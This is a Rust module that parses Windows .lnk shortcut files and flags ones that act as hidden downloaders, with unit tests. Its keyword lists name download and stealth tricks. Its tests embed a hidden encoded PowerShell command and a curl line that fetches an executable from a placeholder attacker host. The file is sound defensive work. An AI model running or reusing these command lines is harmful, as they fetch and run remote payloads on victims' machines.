//! Windows `.lnk` (ShellLink) parser — extracts target, arguments and
//! working directory from the binary shortcut format and flags
//! **hidden downloader** shortcuts (powershell / cmd / mshta / curl with
//! hidden-window or download semantics).

use serde::Serialize;

/// Extracted shortcut contents (only the fields we need).
#[derive(Debug, Clone, Default, Serialize)]
pub struct LnkDetails {
    pub target: String,
    pub arguments: String,
    pub working_dir: String,
    pub relative_path: String,
    pub name: String,
    /// Human-readable summary of why this shortcut is dangerous (None = OK).
    pub suspicious_reason: Option<String>,
}

const LINKFLAGS_HAS_IDLIST: u32 = 0x0000_0001;
const LINKFLAGS_HAS_LINKINFO: u32 = 0x0000_0002;
const LINKFLAGS_HAS_NAME: u32 = 0x0000_0004;
const LINKFLAGS_HAS_RELPATH: u32 = 0x0000_0008;
const LINKFLAGS_HAS_WORKINGDIR: u32 = 0x0000_0010;
const LINKFLAGS_HAS_ARGS: u32 = 0x0000_0020;
const LINKFLAGS_HAS_ICON: u32 = 0x0000_0040;
const LINKFLAGS_IS_UNICODE: u32 = 0x0000_0080;

/// True when the byte stream starts with a plausible ShellLink header
/// (76-byte header, size 0x4C, CLSID {00021401-0000-0000-C000-000000000046}).
pub fn looks_like_lnk(bytes: &[u8]) -> bool {
    if bytes.len() < 20 {
        return false;
    }
    let size = u32::from_le_bytes([bytes[0], bytes[1], bytes[2], bytes[3]]);
    if size != 0x4C {
        return false;
    }
    // CLSID at offset 4: 01 14 02 00 00 00 00 00 C0 00 00 00 00 00 00 46
    bytes[4..20]
        == [0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46]
}

fn read_u16(b: &[u8], at: usize) -> Option<u16> {
    b.get(at..at + 2)
        .map(|s| u16::from_le_bytes([s[0], s[1]]))
}

fn read_u32(b: &[u8], at: usize) -> Option<u32> {
    b.get(at..at + 4)
        .map(|s| u32::from_le_bytes([s[0], s[1], s[2], s[3]]))
}

/// Read one StringData structure (u16 char count + payload).
fn read_string_data(bytes: &[u8], pos: &mut usize, unicode: bool) -> Option<String> {
    let count = read_u16(bytes, *pos)? as usize;
    *pos += 2;
    if unicode {
        let end = *pos + count * 2;
        if end > bytes.len() {
            return None;
        }
        let units: Vec<u16> = bytes[*pos..end]
            .chunks_exact(2)
            .map(|c| u16::from_le_bytes([c[0], c[1]]))
            .collect();
        *pos = end;
        Some(String::from_utf16_lossy(&units))
    } else {
        let end = *pos + count;
        if end > bytes.len() {
            return None;
        }
        let s = String::from_utf8_lossy(&bytes[*pos..end]).into_owned();
        *pos = end;
        Some(s)
    }
}

/// Extract the local base path from an optional LinkInfo block.
fn parse_link_info(bytes: &[u8], pos: &mut usize) -> Option<String> {
    let start = *pos;
    let size = read_u32(bytes, start)? as usize;
    if size < 0x1C || start + size > bytes.len() {
        *pos = start + size.max(4);
        return None;
    }
    let header_size = read_u32(bytes, start + 4)? as usize;
    let flags = read_u32(bytes, start + 8)?;
    let mut local_base: Option<String> = None;
    // LinkInfoFlags bit0 = VolumeIDAndLocalBasePath present
    if flags & 1 != 0 && header_size >= 0x1C {
        let vol_off = read_u32(bytes, start + 12)? as usize;
        let local_off = read_u32(bytes, start + 16)? as usize;
        let path_off = start + local_off;
        if local_off > 0 && path_off < start + size {
            let raw = &bytes[path_off..start + size];
            let end = raw.iter().position(|&b| b == 0).unwrap_or(raw.len());
            local_base = Some(String::from_utf8_lossy(&raw[..end]).into_owned());
        }
        let _ = vol_off;
    }
    *pos = start + size;
    local_base
}

/// Parse a ShellLink structure and analyze it for hidden-downloader tricks.
pub fn parse_lnk(bytes: &[u8]) -> Option<LnkDetails> {
    if !looks_like_lnk(bytes) {
        return None;
    }
    let link_flags = read_u32(bytes, 20)?;
    let mut pos = 76usize;

    // Optional IDList
    if link_flags & LINKFLAGS_HAS_IDLIST != 0 {
        let idlist_size = read_u16(bytes, pos)? as usize;
        pos += 2 + idlist_size;
        if pos > bytes.len() {
            return None;
        }
    }
    // Optional LinkInfo
    if link_flags & LINKFLAGS_HAS_LINKINFO != 0 {
        let target = parse_link_info(bytes, &mut pos);
        let mut details = LnkDetails::default();
        details.target = target.unwrap_or_default();
        // Continue reading StringData below, then merge.
        let rest = read_string_data_block(bytes, pos, link_flags)?;
        merge_string_data(&mut details, rest);
        analyze(&mut details);
        return Some(details);
    }

    let mut details = LnkDetails::default();
    let rest = read_string_data_block(bytes, pos, link_flags)?;
    merge_string_data(&mut details, rest);
    analyze(&mut details);
    Some(details)
}

struct StringDataBlock {
    name: Option<String>,
    rel_path: Option<String>,
    working_dir: Option<String>,
    args: Option<String>,
    icon: Option<String>,
}

fn read_string_data_block(bytes: &[u8], mut pos: usize, flags: u32) -> Option<StringDataBlock> {
    let unicode = flags & LINKFLAGS_IS_UNICODE != 0;
    let mut block = StringDataBlock {
        name: None,
        rel_path: None,
        working_dir: None,
        args: None,
        icon: None,
    };
    if flags & LINKFLAGS_HAS_NAME != 0 {
        block.name = read_string_data(bytes, &mut pos, unicode);
    }
    if flags & LINKFLAGS_HAS_RELPATH != 0 {
        block.rel_path = read_string_data(bytes, &mut pos, unicode);
    }
    if flags & LINKFLAGS_HAS_WORKINGDIR != 0 {
        block.working_dir = read_string_data(bytes, &mut pos, unicode);
    }
    if flags & LINKFLAGS_HAS_ARGS != 0 {
        block.args = read_string_data(bytes, &mut pos, unicode);
    }
    if flags & LINKFLAGS_HAS_ICON != 0 {
        block.icon = read_string_data(bytes, &mut pos, unicode);
    }
    Some(block)
}

fn merge_string_data(details: &mut LnkDetails, block: StringDataBlock) {
    if let Some(n) = block.name {
        details.name = n;
    }
    if let Some(r) = block.rel_path {
        details.relative_path = r;
    }
    if let Some(w) = block.working_dir {
        details.working_dir = w;
    }
    if let Some(a) = block.args {
        details.arguments = a;
    }
}

const SHELL_INTERPRETERS: &[&str] = &[
    "powershell",
    "pwsh",
    "cmd.exe",
    "cmd /c",
    "mshta",
    "curl",
    "wget",
    "certutil",
    "bitsadmin",
    "rundll32",
    "regsvr32",
    "wscript",
    "cscript",
    "iexplore",
    "msiexec",
];

const HIDDEN_MARKERS: &[&str] = &[
    "-w hidden",
    "-windowstyle hidden",
    "-win hidden",
    "windowstyle hidden",
    "/min",
    "-noexit -w",
    "sw_hide",
];

const DOWNLOAD_MARKERS: &[&str] = &[
    "downloadstring",
    "downloadfile",
    "invoke-webrequest",
    "invoke-expression",
    "frombase64string",
    "iex(",
    "-enc",
    "-encodedcommand",
    "http://",
    "https://",
    "ftp://",
    "/c start",
    "bitsadmin /transfer",
    "certutil -urlcache",
    "-url ",
    "-split",
];

fn analyze(details: &mut LnkDetails) {
    let haystack = format!(
        "{} {} {} {} {}",
        details.target,
        details.arguments,
        details.relative_path,
        details.working_dir,
        details.name
    )
    .to_lowercase();

    let interpreter = SHELL_INTERPRETERS.iter().find(|i| haystack.contains(**i));
    let hidden = HIDDEN_MARKERS.iter().find(|h| haystack.contains(**h));
    let downloader = DOWNLOAD_MARKERS.iter().find(|d| haystack.contains(**d));

    if let Some(interp) = interpreter {
        // Hidden downloader: a shell interpreter + hidden window or an
        // actual download verb / URL payload.
        if hidden.is_some() || downloader.is_some() {
            let why = if hidden.is_some() && downloader.is_some() {
                format!(
                    "invokes `{interp}` with a hidden window and download semantics"
                )
            } else if hidden.is_some() {
                format!("invokes `{interp}` with a hidden window")
            } else {
                format!("invokes `{interp}` to fetch remote content")
            };
            details.surgical_reason(why);
        }
    }
}

impl LnkDetails {
    fn surgical_reason(&mut self, why: String) {
        self.suspicious_reason = Some(why);
    }
}

/// Convenience: parse + analyze in one call, returning details or None.
pub fn inspect(bytes: &[u8]) -> Option<LnkDetails> {
    parse_lnk(bytes)
}

/// Build a minimal but valid ShellLink with the given target/args.
/// (Used by tests and by the in-memory simulator.)
pub fn build_lnk(target: &str, args: &str) -> Vec<u8> {
        let mut out = Vec::new();
        out.extend_from_slice(&0x4Cu32.to_le_bytes()); // header size
        out.extend_from_slice(&[0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46]); // CLSID
        let flags = LINKFLAGS_HAS_RELPATH | LINKFLAGS_HAS_ARGS | LINKFLAGS_IS_UNICODE;
        out.extend_from_slice(&flags.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes()); // file attributes
        out.extend_from_slice(&[0u8; 24]); // CreationTime + AccessTime + WriteTime
        out.extend_from_slice(&0u32.to_le_bytes()); // file size
        out.extend_from_slice(&0u32.to_le_bytes()); // icon index
        out.extend_from_slice(&1u32.to_le_bytes()); // show command
        out.extend_from_slice(&0u16.to_le_bytes()); // hotkey
        out.extend_from_slice(&[0u8; 10]); // Reserved1(4) + Reserved2(4) + Reserved3(2)
        assert_eq!(out.len(), 76, "ShellLinkHeader must be exactly 76 bytes");
        // StringData: RelPath then Args (unicode, char counts)
        let rel: Vec<u16> = target.encode_utf16().collect();
        out.extend_from_slice(&(rel.len() as u16).to_le_bytes());
        for u in rel {
            out.extend_from_slice(&u.to_le_bytes());
        }
        let arg: Vec<u16> = args.encode_utf16().collect();
        out.extend_from_slice(&(arg.len() as u16).to_le_bytes());
        for u in arg {
            out.extend_from_slice(&u.to_le_bytes());
        }
        out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_hidden_powershell_downloader() {
        let lnk = build_lnk(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
        );
        assert!(looks_like_lnk(&lnk));
        let details = inspect(&lnk).expect("parses");
        assert!(details.arguments.to_lowercase().contains("-w hidden"));
        let reason = details.suspicious_reason.expect("must be suspicious");
        assert!(reason.contains("powershell"), "reason: {reason}");
        assert!(reason.contains("hidden"), "reason: {reason}");
    }

    #[test]
    fn benign_shortcut_is_clean() {
        let lnk = build_lnk(r"C:\Program Files\MyApp\app.exe", "--profile work");
        let details = inspect(&lnk).expect("parses");
        assert!(details.suspicious_reason.is_none());
        assert!(details.arguments.contains("--profile"));
    }

    #[test]
    fn curl_downloader_detected() {
        let lnk = build_lnk(r"C:\Windows\System32\cmd.exe", "/c curl http://evil.example/x.exe -o %TEMP%\\x.exe");
        let details = inspect(&lnk).expect("parses");
        let reason = details.suspicious_reason.expect("must be suspicious");
        // The interpreter hit is `cmd.exe`; the downloader verb (curl/http)
        // is what arms the detection.
        assert!(reason.contains("cmd.exe") || reason.contains("curl"), "reason: {reason}");
        assert!(reason.contains("fetch"), "reason: {reason}");
        assert!(details.arguments.to_lowercase().contains("curl"));
    }

    #[test]
    fn non_lnk_bytes_rejected() {
        assert!(parse_lnk(b"MZ\x90\x00 not a shortcut").is_none());
        assert!(parse_lnk(b"").is_none());
    }
}
